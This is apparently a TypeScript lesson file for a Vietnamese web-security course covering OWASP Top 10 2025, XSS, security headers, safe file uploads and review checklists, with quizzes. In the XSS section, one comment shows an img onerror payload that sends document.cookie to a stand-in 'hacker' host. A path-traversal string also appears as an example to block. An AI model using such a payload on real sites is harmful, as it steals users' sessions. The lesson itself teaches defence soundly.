// Nguyên lý bảo mật và OWASP.
import type { Unit } from '../../types';

const unit: Unit = {
  intro: 'AI viết code rất nhanh nhưng hay bỏ sót kiểm tra quyền và validate. Người review cuối cùng là bạn. Một lỗ hổng ở app nội bộ công ty có thể làm lộ lương, giấy tờ tùy thân, số tài khoản của mọi nhân viên.',
  src: ['owasp', 'sheets', 'portswigger'],
  lecture: [
    { k: 'h', t: 'Nguyên lý nền' },
    { k: 'list', items: [
      '**CIA:** Bảo mật (Confidentiality), Toàn vẹn (Integrity), Sẵn sàng (Availability).',
      '**Quyền tối thiểu:** mỗi người, mỗi dịch vụ chỉ có đúng quyền cần thiết.',
      '**Phòng thủ nhiều lớp:** validate ở frontend và backend và ràng buộc trong DB.',
      '**Không tin đầu vào:** mọi thứ từ client (body, query, header, cookie, tên file upload) đều có thể bị giả mạo.',
      '**Mặc định an toàn:** tính năng mới mặc định khoá, mở quyền có chủ đích.',
    ] },
    { k: 'h', t: 'OWASP Top 10 bản 2025, kèm ví dụ' },
    { k: 'bang', head: ['Mã', 'Lỗ hổng', 'Ví dụ', 'Phòng chống'], rows: [
      ['A01', 'Phân quyền sai (Broken Access Control)', 'Đổi `/bang-luong/42` thành `/43` và xem được lương người khác. Tool tải PDF từ URL bị lợi dụng gọi vào mạng nội bộ (SSRF)', 'Kiểm tra quyền sở hữu ở backend cho mọi request, chặn IP nội bộ'],
      ['A02', 'Cấu hình sai (Security Misconfiguration)', 'Bật debug ở production, bucket để công khai', 'Checklist cấu hình, header bảo mật'],
      ['A03', 'Chuỗi cung ứng phần mềm (Software Supply Chain Failures)', 'Thư viện npm cũ có lỗ hổng, hoặc gói bị cài mã độc', '`npm audit`, Dependabot, giữ file lock'],
      ['A04', 'Mật mã sai (Cryptographic Failures)', 'Lưu mật khẩu bằng MD5, gửi dữ liệu qua HTTP', 'Argon2id hoặc bcrypt, HTTPS mọi nơi, mã hóa cột nhạy cảm'],
      ['A05', 'Injection', 'SQL injection, XSS, chèn lệnh khi gọi chương trình chuyển PDF', 'Truy vấn có tham số, không ghép chuỗi vào lệnh'],
      ['A06', 'Thiết kế không an toàn (Insecure Design)', 'Lấy lại mật khẩu bằng câu hỏi bí mật dễ đoán', 'Nghĩ về cách bị phá từ lúc thiết kế'],
      ['A07', 'Xác thực yếu (Authentication Failures)', 'Không giới hạn số lần đăng nhập sai', 'Rate limit, MFA, khóa tạm'],
      ['A08', 'Tin dữ liệu chưa kiểm chứng (Software or Data Integrity Failures)', 'Tự cập nhật phần mềm mà không kiểm tra chữ ký', 'Kiểm tra chữ ký, chỉ lấy từ nguồn tin cậy'],
      ['A09', 'Thiếu log và cảnh báo (Security Logging & Alerting Failures)', 'Bị tấn công mà không ai biết', 'Log đăng nhập, đổi quyền, truy cập dữ liệu nhạy cảm, có cảnh báo'],
      ['A10', 'Xử lý lỗi kém (Mishandling of Exceptional Conditions)', 'Kiểm tra quyền bị lỗi rồi cho qua luôn', 'Lỗi thì từ chối, không lộ chi tiết ra ngoài'],
    ] },
    { k: 'p', t: 'SQL injection và chuyện xem trộm dữ liệu bằng cách đổi mã trên đường dẫn đã có ở bài Bảo mật cho web nhỏ. Bài này đi tiếp phần còn lại.' },
    { k: 'nho', kind: 'luu-y', t: '**Trong game online:** client gửi “tôi nhặt được 9999 vàng” mà server tin là hỏng cả nền kinh tế. Server phải là nơi duy nhất quyết định (server-authoritative).' },
    { k: 'h', t: 'XSS: chữ người dùng biến thành mã' },
    { k: 'ma', l: [
      '// SAI: tên người chơi là <img src=x onerror="fetch(\'//hacker/?c=\'+document.cookie)">',
      'chatBox.innerHTML += `<b>${ten}</b>: ${noiDung}`;',
      '// ĐÚNG: dùng textContent (React tự escape, trừ dangerouslySetInnerHTML)',
      'const dong = document.createElement("div"); dong.textContent = `${ten}: ${noiDung}`; chatBox.append(dong);',
      '// Thêm lớp bảo vệ: Content-Security-Policy, cookie HttpOnly',
    ] },
    { k: 'hoi', q: 'Trong khung chat, đoạn nào an toàn khi hiện tên người chơi?', o: ['`dong.textContent = ten`', '`dong.innerHTML = ten`', '`document.write(ten)`'], a: 0, e: 'textContent coi mọi thứ là chữ. Hai cách kia biến chữ người dùng gõ thành mã HTML.' },
    { k: 'h', t: 'Header bảo mật nên có' },
    { k: 'ma', l: [
      'import helmet from "helmet";',
      'app.use(helmet({',
      '  contentSecurityPolicy: { directives: { defaultSrc: ["\'self\'"], imgSrc: ["\'self\'", "https://cdn.shop.example"] } },',
      '}));',
      '// Thêm: Strict-Transport-Security, X-Content-Type-Options: nosniff, Referrer-Policy, frame-ancestors \'none\'',
    ] },
    { k: 'h', t: 'Upload file an toàn' },
    { k: 'list', items: [
      'Giới hạn kích thước, kiểm tra loại file bằng **nội dung** (magic bytes: PDF bắt đầu bằng `%PDF`), không tin phần đuôi tên.',
      'Đổi tên file thành UUID, không dùng tên người dùng gửi (chống `../../etc/passwd`).',
      'Lưu ngoài thư mục web, xử lý trong container giới hạn tài nguyên, xoá sau khi xong.',
      'Đặt thời gian tối đa cho việc xử lý (PDF độc có thể làm treo thư viện).',
    ] },
    { k: 'h', t: 'Checklist review bảo mật code (dán vào prompt khi nhờ AI review)' },
    { k: 'list', num: true, items: [
      'Endpoint nào thiếu kiểm tra đăng nhập/quyền?',
      'Có chỗ nào ghép chuỗi vào SQL, shell, HTML?',
      'Dữ liệu đầu vào được validate chưa, có giới hạn độ dài/kích thước?',
      'Có trả về trường nhạy cảm không cần thiết?',
      'Secret có bị hard-code không?',
      'Thư viện có lỗ hổng đã biết không?',
    ] },
    { k: 'lam', h: 'Bài tập', steps: [
      '**Dễ:** Chạy `npm audit` và bật Dependabot cho mọi repo của bạn.',
      '**Vừa:** Học xong 10 bài lab miễn phí đầu tiên ở PortSwigger Web Security Academy (SQL injection, XSS, Access control).',
      '**Khó:** Tự review bảo mật app nội bộ công ty theo checklist trên, viết báo cáo: lỗ hổng, mức độ, cách tái hiện, cách vá. Rồi vá và viết test chứng minh đã vá.',
    ] },
  ],
  notes: [
    { h: 'Phòng thủ nhiều lớp', tag: 'Nguyên lý', p: 'Kiểm tra ở giao diện, ở API và ràng buộc trong database. Một lớp thủng thì còn lớp khác.' },
    { h: 'Chống XSS', tag: 'Hiển thị', p: 'Dùng `textContent` hoặc để React tự thoát ký tự. Thêm Content-Security-Policy và cookie `HttpOnly` làm lớp sau.' },
    { h: 'Nhận file từ người lạ', tag: 'Upload', p: 'Giới hạn dung lượng, kiểm tra nội dung file, đổi tên thành UUID, để ngoài thư mục web, giới hạn thời gian xử lý.' },
    { h: 'SSRF', tag: 'Gọi URL hộ', p: 'Khi server tải một URL do người dùng đưa, họ có thể bắt nó gọi vào mạng nội bộ. Chặn IP nội bộ và chỉ cho domain trong danh sách.' },
  ],
  ex: [
    { t: 'mc', q: 'Client game gửi “tôi vừa nhặt 9999 vàng” và server cộng luôn. Sai ở đâu?', o: ['Server tin dữ liệu từ client', 'Thiếu index', 'Dùng WebSocket', 'Quên nén ảnh'], a: 0, e: 'Server phải tự tính: có quái đó không, có đứng đủ gần không, rơi bao nhiêu.' },
    { t: 'mc', q: 'Vì sao không tin phần đuôi .pdf trong tên file?', o: ['Ai cũng đổi tên file được, phải xem nội dung', 'Vì PDF nặng', 'Vì Windows ẩn đuôi', 'Vì đuôi phải viết hoa'], a: 0, e: 'File PDF thật bắt đầu bằng %PDF. Đó là một dấu hiệu tốt hơn tên.' },
    { t: 'fill', q: 'Điền cách gán an toàn:', doc: { n: 'chat.js', l: ['const dong = document.createElement("div");', 'dong.___ = tinNhan;'] }, o: ['textContent', 'innerHTML', 'outerHTML', 'onclick'], a: 0, e: 'textContent không chạy mã nằm trong tin nhắn.' },
    { t: 'mc', q: 'OWASP Top 10 bản 2025 xếp lỗi nào ở vị trí số một?', o: ['Broken Access Control', 'Injection', 'Cryptographic Failures', 'Mất mạng'], a: 0, e: 'Phân quyền sai vẫn đứng đầu như bản 2021.' },
    { t: 'order', q: 'Sắp xếp cách xử lý một file người dùng tải lên:', items: ['Kiểm tra dung lượng', 'Kiểm tra loại bằng nội dung', 'Đổi tên thành UUID', 'Xử lý trong container có giới hạn thời gian', 'Xóa file khi xong'], e: 'Kiểm tra rẻ làm trước, xử lý nặng làm trong môi trường bị giới hạn.' },
  ],
};
export default unit;
